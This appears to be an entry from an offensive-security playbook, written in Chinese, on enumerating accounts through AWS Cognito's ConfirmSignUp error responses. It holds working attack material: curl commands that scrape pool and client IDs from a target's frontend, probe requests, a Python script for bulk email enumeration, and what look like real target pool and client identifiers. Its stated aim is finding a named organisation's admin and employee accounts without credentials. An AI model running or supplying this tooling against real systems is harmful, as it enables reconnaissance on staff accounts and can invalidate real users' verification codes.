# AWS Cognito ConfirmSignUp 用户存在性枚举（未启用 PreventUserExistenceErrors）

## 结论/价值

Cognito 的 `ConfirmSignUp` 在用户池**未设置 `PreventUserExistenceErrors = ENABLED`**（旧池默认 `LEGACY`，或显式关闭）时，会按用户名是否存在返回不同异常。同一个 App Client、同一个错误验证码下：

| 用户名状态 | 响应 |
|---|---|
| 不存在 | HTTP 400 `{"__type":"ExpiredCodeException","message":"Invalid code provided, please request a code again."}` |
| 存在且未确认（UNCONFIRMED） | HTTP 400 `{"__type":"CodeMismatchException","message":"Invalid verification code provided, please try again."}` |
| 存在且已确认（CONFIRMED） | 未在本环境实测，常见另一态（如 `NotAuthorizedException: User cannot be confirmed. Current status is CONFIRMED.`）。批量前先用已知账号校准 |

因此 **`CodeMismatchException` 是干净的正向信号**，无需任何凭证即可按邮箱枚举池内管理员账号。

### 关键：这是「池级」配置差异，不是全局行为

同一组织、同一 region 的多组用户池可同时存在两种表现，**必须逐池校准**。某靶标 6 个 client 的实测结果：

| 池（client） | 不存在用户 | 已存在未确认用户 | oracle |
|---|---|---|---|
| mwcom_prod `5qnfe7i38afites2dqtm4flqb0` | ExpiredCodeException | **CodeMismatchException** | ✅ 成立 |
| mwcom_dev `e3d5odi803j6isr1f83tsubve` | ExpiredCodeException | **CodeMismatchException** | ✅ 成立（对该池命中的账号） |
| mwus_prod `5enrc21k01q0nn675vrb8o9auk` | ExpiredCodeException | ExpiredCodeException | ❌ 已统一化 |
| mwus_dev `5ubst7taeidb8sog8fo6e0lo8j` | ExpiredCodeException | ExpiredCodeException | ❌ |
| hit_prod `4ceidm3iut8tvstdelp7d7injm` | ExpiredCodeException | ExpiredCodeException | ❌ |
| hit_dev `5g7550vmims5hfl7q6qd1r6m7k` | ExpiredCodeException | ExpiredCodeException | ❌ |

结论：一个 client 上全是 `ExpiredCodeException` **不代表账号不存在**，只代表该池已启用统一化保护。换池/换 client（尤其是 prod 与 dev、不同品牌的池）再试。

与同库 `aws-cognito-forgotpassword-unverified-contact-user-enum-orac`（id 1132）的区别：
- 本条走 `ConfirmSignUp`，判据是 `ExpiredCodeException` vs `CodeMismatchException`；
- 1132 走 `ForgotPassword`，判据是 400 `InvalidParameterException(no registered/verified email or phone_number)` vs 200；
- **两者互补**：ForgotPassword 对「存在但已绑验证邮箱」的账号不可证否，ConfirmSignUp 则只看是否 UNCONFIRMED 状态；同一候选池两边交叉更准。本靶标中同一池里 `SignUp` / `ResendConfirmationCode` / `ForgotPassword` 都返回统一模拟响应，只有 `ConfirmSignUp` 漏了保护。

## 前置条件

1. 目标的 **User Pool ID**（形如 `eu-west-1_XXXXXXXXX`）与 **App Client ID**。
   - 二者均为**公开标识，不是密钥**，一般可从管理端前端 bundle / `env.js` / `config.js` / `amazon-cognito-identity-js` 配置中直接提取：
     ```bash
     curl -s https://<admin-host>/ | grep -oE '([a-z]{2}-[a-z]+-[0-9]+)_[A-Za-z0-9]{9}'
     curl -s https://<admin-host>/env.js
     curl -s https://<admin-host>/config.js
     curl -s https://<admin-host>/static/js/main.*.js | grep -oE '"?(clientId|ClientId)"?\s*[:=]\s*"[^"]+"'
     ```
   - 本靶标实测池与 client（均为前端可得的公开值）：
     - prod：池 `eu-west-1_CGW62AskE`，client `5qnfe7i38afites2dqtm4flqb0`
     - dev：池 `eu-west-1_gxiMUwhn0`，client `e3d5odi803j6isr1f83tsubve`
2. 知道 region（池 ID 下划线前半段即是）。
3. 出网可直连 `cognito-idp.<region>.amazonaws.com`；平台代理若返回统一错误页，加 `--noproxy '*'` 直连（Cognito 不在业务站 WAF 后面）。

## 复现步骤

### 1) 阴性对照（必做，先确认 oracle 在位）

```bash
curl -s --noproxy '*' -w '\nHTTP %{http_code}\n' \
  -X POST 'https://cognito-idp.eu-west-1.amazonaws.com' \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.ConfirmSignUp' \
  -d '{"ClientId":"<ClientId>","Username":"zz-nonexist-a1b2c3@example.com","ConfirmationCode":"000000"}'
```

期望：

```http
HTTP/1.1 400 Bad Request
{"__type":"ExpiredCodeException","message":"Invalid code provided, please request a code again."}
```

### 2) 判定候选

```bash
curl -s --noproxy '*' -w '\nHTTP %{http_code}\n' \
  -X POST 'https://cognito-idp.eu-west-1.amazonaws.com' \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.ConfirmSignUp' \
  -d '{"ClientId":"<ClientId>","Username":"<candidate@corp-domain>","ConfirmationCode":"000000"}'
```

命中（存在且未确认）：

```http
HTTP/1.1 400 Bad Request
{"__type":"CodeMismatchException","message":"Invalid verification code provided, please try again."}
```

> 判据成立的最低要求：**阴性对照与候选在同一 client 下响应 `__type` 不同**。只看到 `CodeMismatchException`、没有阴性对照，不足以定性（有些池对所有输入都回同一句，需先排除）。

### 3) 批量枚举脚本

```python
# cognito_confirm_enum.py  — 用法: python3 cognito_confirm_enum.py <client_id> <names.txt>
import json, sys, time, urllib.request, urllib.error

REGION = "eu-west-1"
URL    = f"https://cognito-idp.{REGION}.amazonaws.com"
CLIENT = sys.argv[1]

def confirm_signup(username):
    body = json.dumps({"ClientId": CLIENT, "Username": username,
                       "ConfirmationCode": "000000"}).encode()
    req = urllib.request.Request(URL, data=body, method="POST", headers={
        "Content-Type": "application/x-amz-json-1.1",
        "X-Amz-Target": "AWSCognitoIdentityProviderService.ConfirmSignUp",
    })
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

for name in [x.strip() for x in open(sys.argv[2], encoding="utf-8") if x.strip()]:
    code, text = confirm_signup(name)
    if "CodeMismatchException" in text:
        verdict = "EXISTS(UNCONFIRMED)"
    elif "ExpiredCodeException" in text:
        verdict = "not-exist"
    else:
        verdict = "other"
    print(f"{name:45s} {code} {verdict:20s} {text[:90]}")
    time.sleep(1.2)   # 串行限速，避免触发 Cognito 频率限制
```

```bash
python3 cognito_confirm_enum.py <ClientId> names.txt
```

## 判据

- `HTTP 400` + `__type=CodeMismatchException` → **用户名存在且处于 UNCONFIRMED**（命中）。
- `HTTP 400` + `__type=ExpiredCodeException` → 该 username 在此池中不存在，**或该池已统一化**（用阴性对照两者都是同一句时即后者）。
- 其它 `__type` 见下节。

## 失败时的常见原因

- **全部返回 `ExpiredCodeException`，连已知存在的账号也是**：① 池已启用 `PreventUserExistenceErrors=ENABLED`；② 或输入的 `Username` 形态不对（见 alias 一条）。先换同 org 的另一个池/client 复核，别急着判「账号不存在」。
- **`NotAuthorizedException`（如 `SignUp is not permitted for this user pool` / `Invalid client`）**：ClientId 错、client 未启用相关 auth flow，或池禁用了注册。
- **`UserNotFoundException`**：user pool 以 email/phone 作 **alias** 时，`Username` 必须是 alias 形态（邮箱），用裸用户名会一律查不到。反之若池以 username 为主键，带 `@` 的邮箱也可能查不到。
- **`TooManyRequestsException` / `LimitExceededException`**：Cognito 有速率限制，降速到 ≥1.5s/请求，不要并发。
- **`ResourceNotFoundException` / `UnrecognizedClientException`**：池 ID / region / client 拼错，或 client 属于另一个池（client 不跨池通用）。
- **经平台代理返回统一 403/502**：加 `--noproxy '*'` 直连 AWS 端点。

## 注意事项 / 副作用

- 每次 `ConfirmSignUp` 提交错误码会计入该用户的确认尝试次数；Cognito 对连续失败有限制，可能使原有效验证码提前失效，并对真实用户产生干扰。**串行、低频（≥1.2s）、只打自有或字典候选**。
- 命中的是员工个人邮箱，落盘/汇报/入库时按需脱敏。
- 本条目只覆盖「用户枚举」。能否升级为后台登录取决于池本身其它配置（弱口令、alias、自定义 challenge、前端硬编码密钥等），不属本条范围。

## 关联

- AWS Cognito ForgotPassword 同类 oracle：`aws-cognito-forgotpassword-unverified-contact-user-enum-orac`（id 1132）
- 同靶标的其它账号枚举面：Firebase Identity Toolkit signInWithPassword 三态枚举（`firebase-identitytoolkit-signin-three-state-enum-no-appcheck`，id 1303）
